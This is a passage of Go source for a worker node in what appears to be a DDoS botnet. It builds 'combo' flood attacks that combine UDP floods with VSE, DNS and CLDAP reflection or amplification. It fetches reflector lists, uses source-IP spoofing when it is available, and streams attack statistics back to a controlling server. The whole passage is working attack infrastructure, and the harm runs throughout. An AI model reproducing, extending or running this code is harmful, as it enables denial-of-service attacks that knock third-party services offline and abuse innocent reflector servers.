				log.Printf("[worker] combo task %s: sub reflector %s but spoof unavailable & fallback off — FORCED fallback to udp_stdhex", task.TaskId, subMethod)
			} else {
				log.Printf("[worker] combo task %s: sub reflector %s → fallback to UDP", task.TaskId, subMethod)
			}
			subMethod = "udp_stdhex"
		}
		subCfg := attack.AttackConfig{
			Method:       subMethod,
			Threads:      int(sub.Threads),
			PacketSize:   int(sub.PacketSize),
			RateLimitPPS: sub.RateLimitPps,
			RateLimitBPS: sub.RateLimitBps,
			Game:         sub.Game,
			BurstMode:    sub.BurstMode,
			JitterMs:     int(sub.JitterMs),
			CanSpoofIP:   w.canSpoofIP.Load(),
		}
		// 子攻击未单独限速时继承 combo 顶层限速，避免顶层配置被静默忽略
		if subCfg.RateLimitPPS <= 0 && task.RateLimitPps > 0 {
			subCfg.RateLimitPPS = task.RateLimitPps
		}
		if subCfg.RateLimitBPS <= 0 && task.RateLimitBps > 0 {
			subCfg.RateLimitBPS = task.RateLimitBps
		}
		switch subMethod {
		case "vse_reflector":
			w.fetchReflectorsFromPoolInto(&subCfg.Targets, "vse")
		case "dns_reflector":
			needDNS = true
			w.fetchReflectorsFromPoolInto(&subCfg.Targets, "dns")
		case "cldap_reflector":
			w.fetchReflectorsFromPoolInto(&subCfg.Targets, "cldap")
		}
		subCfgs = append(subCfgs, subCfg)
	}

	if needDNS {
		w.fetchDNSAmp()
	}

	log.Printf("[worker] starting combo task %s with %d sub-attacks", task.TaskId, len(subCfgs))
	for i, s := range subCfgs {
		log.Printf("[worker]   sub-%d: %s threads=%d targets=%d", i, s.Method, s.Threads, len(s.Targets))
	}

	session := attack.StartComboAttack(cfg, subCfgs)
	w.tasksMu.Lock()
	w.activeComboTasks[task.TaskId] = session
	w.tasksMu.Unlock()
	go w.streamComboStats(task.TaskId, session)
}

func (w *Worker) streamComboStats(taskID string, session *attack.ComboSession) {
	// 无论何种路径退出都必须清理 map 条目，否则该任务永远无法重启
	defer func() {
		w.tasksMu.Lock()
		delete(w.activeComboTasks, taskID)
		w.tasksMu.Unlock()
	}()

	// 快照配置：assignedID/authToken 可能被主循环（重注册/迁移）改写，
	// 此 goroutine 后续只使用本次快照，避免数据竞争
	_, authToken, assignedID := w.getConfig()

	// stats 流携带 worker token：Controller 端据此认证
	streamCtx := metadata.AppendToOutgoingContext(context.Background(),
		"authorization", "Bearer "+authToken)
	stream, err := w.client.ReportStats(streamCtx)
	if err != nil {
		log.Printf("[worker] combo stats stream error: %v", err)
		// 攻击仍在进行：等真正结束后再上报完成
		<-session.DoneChan
		snap := session.Snapshot()
		w.reportCompleteViaHTTP(taskID, snap)
		return
	}

	interval := w.getStatsInterval()
	ticker := time.NewTicker(interval)
	defer ticker.Stop()

	done := make(chan struct{})
	go func() {
		<-session.DoneChan
		close(done)
	}()

	adjustTicker := time.NewTicker(3 * time.Second)
	defer adjustTicker.Stop()

	for {
		select {
		case <-done:
			snap := session.Snapshot()
			// 最终完成推送必须检查错误：失败时补 HTTP fallback，
			// 防止流断开导致 Controller 超时重试整段重跑
			if err := stream.Send(&pb.WorkerStatsPush{
				TaskId:         taskID,
				WorkerId:       assignedID,
				PacketsSent:    snap.PacketsSent,
				BytesSent:      snap.BytesSent,
				Errors:         snap.Errors,
				CurrentPps:     snap.PPS,
				CurrentBps:     snap.BPS,
				ElapsedSeconds: snap.Elapsed,
				Finished:       true,
			}); err != nil {
				w.reportCompleteViaHTTP(taskID, snap)
				log.Printf("[worker] combo final stats push failed for task %s, fallback to HTTP: %v", taskID, err)
			}
			stream.CloseAndRecv()
			log.Printf("[worker] combo task %s completed: %d pkts", taskID, snap.PacketsSent)
			return
		case <-adjustTicker.C:
			newInterval := w.getStatsInterval()
			if newInterval != interval {
				interval = newInterval
				ticker.Reset(interval)
			}
		case <-ticker.C:
			snap := session.Snapshot()
			if err := stream.Send(&pb.WorkerStatsPush{
				TaskId:         taskID,
				WorkerId:       assignedID,
				PacketsSent:    snap.PacketsSent,
				BytesSent:      snap.BytesSent,
				Errors:         snap.Errors,
				CurrentPps:     snap.PPS,
				CurrentBps:     snap.BPS,
				ElapsedSeconds: snap.Elapsed,
				Finished:       false,
			}); err != nil {
				log.Printf("[worker] combo stats send failed for task %s, stopping reports: %v", taskID, err)
				// 注意：不能提前上报完成——攻击仍在进行。
				// 等任务真正结束后（done）补报完成状态（HTTP fallback）。
				<-done
				snap = session.Snapshot()
				w.reportCompleteViaHTTP(taskID, snap)
				log.Printf("[worker] combo task %s completed (reported via HTTP fallback after stream loss)", taskID)
				return
			}
		}
	}
}

func isReflectorMethod(method string) bool {
	switch method {
	case "vse_reflector", "dns_reflector", "cldap_reflector":
		return true
	default:
		return false
	}
}
